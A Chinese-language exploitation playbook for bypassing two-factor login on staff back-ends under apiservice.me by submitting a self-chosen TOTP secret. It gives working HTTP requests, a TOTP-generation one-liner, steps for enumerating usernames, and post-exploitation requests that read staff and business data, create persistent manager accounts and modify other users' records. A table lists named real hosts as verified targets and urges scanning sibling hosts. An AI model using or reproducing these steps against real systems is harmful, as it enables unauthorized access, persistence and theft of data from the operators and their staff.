# verify-2fa 信任客户端 secret → 无口令取得后台会话

## 前置条件
- 网络可达目标后台域名（本例 `https://<host>`，服务标识 `iss=ReportAds` / `iss=ReportKIM88`）。
- 目标存在「服务端未保存 TOTP secret」的账号。判定方法见下面「账号状态探测」，无需任何口令。
- 已知至少一个真实工号；同一运营方的兄弟主机（同 `*.apiservice.me`）通常能通过已拿下的会话分页读出员工表。

## 1. 探测账号状态（区分三种情况）
```http
POST /api/auth/verify-2fa HTTP/1.1
Host: <host>
Content-Type: application/json

{"username":"<user>","code":"000000"}
```
| 响应文案 | 长度量级 | 含义 | 是否可利用 |
|---|---|---|---|
| `Mã xác thực không đúng`（验证码不正确） | ~83B | 账号存在，服务端有 secret，用服务端 secret 校验 | 否 |
| `Secret không được cung cấp. Vui lòng đăng nhập lại`（未提供 secret） | — | 账号存在，服务端无 secret，期望客户端补 | **是** |
| `Không tìm thấy người dùng`（找不到用户） | ~87B | 账号不存在 | 否 |

同一份响应体里若回 `needs2FA=true` 但服务端无 secret，也归入第 2 类。
三种响应体长度不同（201 成功 / 83B / 87B）本身就是「账号状态分档而非统一拦截」的证据，顺手记下 Content-Length 便于对照。

## 2. 本地算 TOTP（RFC 6238 / SHA1 / 30s / 6 位）
```bash
python3 -c 'import hmac,hashlib,base64,struct,time;
S="JBSWY3DPEHPK3PXP";
k=base64.b32decode(S);
c=struct.pack(">Q",int(time.time())//30);
h=hmac.new(k,c,hashlib.sha1).digest();
o=h[-1]&15;
print(str((struct.unpack(">I",h[o:o+4])[0]&0x7fffffff)%1000000).zfill(6))'
```
secret 可以任意自选（`JBSWY3DPEHPK3PXP` 是常用测试值，也可用 `GEZDGNBVGY3TQOJQ`），只要与请求体里的 `secret` 一致即可。

## 3. 换取会话（无口令）
```http
POST /api/auth/verify-2fa HTTP/1.1
Host: <host>
Content-Type: application/json

{"username":"<user>","code":"<上一步 6 位码>","secret":"JBSWY3DPEHPK3PXP"}
```
判据：`HTTP 201`，响应含
```json
{"access_token":"eyJhbGciOiJIUzI1NiIs...","user":{"username":"<user>","role":"manager","department":"<dept>"}}
```
`user.role` 即该账号真实角色，JWT claims 里同样带 `role`/`department`/`sv`/`iss`/`exp`。
对 sm.apiservice.me 的 `tem` 实测：201 / 413B，payload `{"username":"tem","role":"user","sv":29,"iss":"ReportKIM88","exp":"+12h"}`，`needsPasswordChange=false`。

## 4. 后台读写取证（Bearer）
manager 视角：
```http
GET /api/users HTTP/1.1
Host: <host>
Authorization: Bearer <access_token>
```
→ 200，`{"items":[{username,role,department,assigned,sharedDesk,sessionVersion,createdBy,...}],"total":N,"page":1,"limit":20,"totalPages":M}`

```http
GET /api/users/me
GET /api/kpi?period=day
GET /api/kpi?period=week
```
→ `/api/users/me` 返回 `permissions` 数组（实测 `users,ip-whitelist,agents,reports,sale-info`）；
→ `/api/kpi` 返回按团队聚合的真实运营数据 `actuals.deposit / totalBet / profitLose`，week 还含目标值。

写入/持久化：
```http
POST /api/users HTTP/1.1
Content-Type: application/json
Authorization: Bearer <access_token>

{"username":"<newuser>","password":"<REDACTED>","department":"<dept>","role":"manager"}
```
→ 201，`{"_id":"...","username":"...","role":"manager","isActive":true,"createdBy":"<原账号>"}`
新建账号首次 `POST /api/auth/login` 会返回 `{"needs2FA":true,"isFirstTime":true,"secret":"<base32>","qrCode":...}`——直接用该 secret 走第 3 步即可再次拿 manager 会话。

跨账号写：
```http
PATCH /api/users/<victim_id> HTTP/1.1
Content-Type: application/json
Authorization: Bearer <access_token>

{}
```
→ 200，响应 `updatedBy=<原账号>`、`updatedAt` 刷新，证明可改他人账号文档（访问控制未按归属校验）。

user 视角（低权限账号同样值得用，读业务数据即可成证）：
```http
GET /api/users/me HTTP/1.1
Authorization: Bearer <access_token>
```
→ 200 `{"id":"<oid>","username":"tem","role":"user"}`

```http
GET /api/agents?page=1&limit=20 HTTP/1.1
Authorization: Bearer <access_token>
```
→ 200 / 7269B，`{"items":[{"name":"...","adPlatform":"","isCooperative":true,"isActive":true,"adCosts":...,"createdAt":"..."}],"total":58,"page":1,"limit":20,"totalPages":3}`
`adPlatform` 取值为空 / `FACEBOOK-PWA` / `GOOGLE-PLAY`，即推广渠道与投放平台清单。

`GET /api/users` 同 token → 403 / 80B `{"message":"Không có quyền truy cập"}`（RBAC 生效，role=user 拿不到员工表）。

## 5. 已验证实例对照表
| 主机 | 品牌 iss | 命中工号真实 role | 拿到什么 |
|---|---|---|---|
| mark.apiservice.me（finding#244） | ReportAds | mark / manager | /api/users total=22、KPI 日周流水、POST 建号、PATCH 改他人 |
| sm.apiservice.me（finding#246） | ReportKIM88 | tem / user | /api/users/me、/api/agents total=58（渠道/合作代理/投放平台），/api/users 403 |

同接口同根因，说明这是运营方白标后台模板的结构性缺陷：凡是 `*.apiservice.me` 上的同类 staff 服务，先按第 1 节把工号扫一遍分档。

## 失败时的常见原因
- 账号在服务端已有 secret（如 `admin`）：请求体里的 secret 被忽略，统一返回 `Mã xác thực không đúng`（401 / ~83B）。换「服务端无 secret」的账号。
- 工号猜错/拼错：返回 `Không tìm thấy người dùng`（401 / ~87B）。工号是 2–5 位小写短名（tem/mark/...），别用 admin/manager/sm 这类想当然的名字。
- TOTP 码过期：必须在同一 30s 窗口内算码并提交，跨窗口会报验证码错误（服务端通常容忍 ±1 窗口，别赌）。
- secret 与 code 不同源：`code` 必须由请求体里的那个 `secret` 算出，用别的 secret 算的码不对。
- 接口路径写错：`POST /api/auth/verify-2faXX` → 404 `Cannot POST /api/...`（86B），可用作路径存在性对照。
- 频率控制：实测 1 req/s 串行无封锁；批量扫工号时保持串行，`curl --noproxy '*'` 走直连避免代理池误判。
- `/api/auth/change-password` 有鉴权且按管辖范围过滤，对非下属账号返回 `Không tìm thấy người dùng`——不要把它当作通杀重置点。

## 同类目标推广
NestJS/Express 后台若把 2FA 校验写成 `speakeasy.totp.verify({secret: req.body.secret ?? user.totpSecret, token: req.body.code})`，或登录流程把 secret 下发到前端再回传校验，即命中本模式。指纹：`/api/auth/verify-2fa`、`needs2FA`、`isFirstTime` 字段 + 首次登录响应回传 secret/qrCode。白标运营方一次泄露可横向复制到同域其他品牌主机。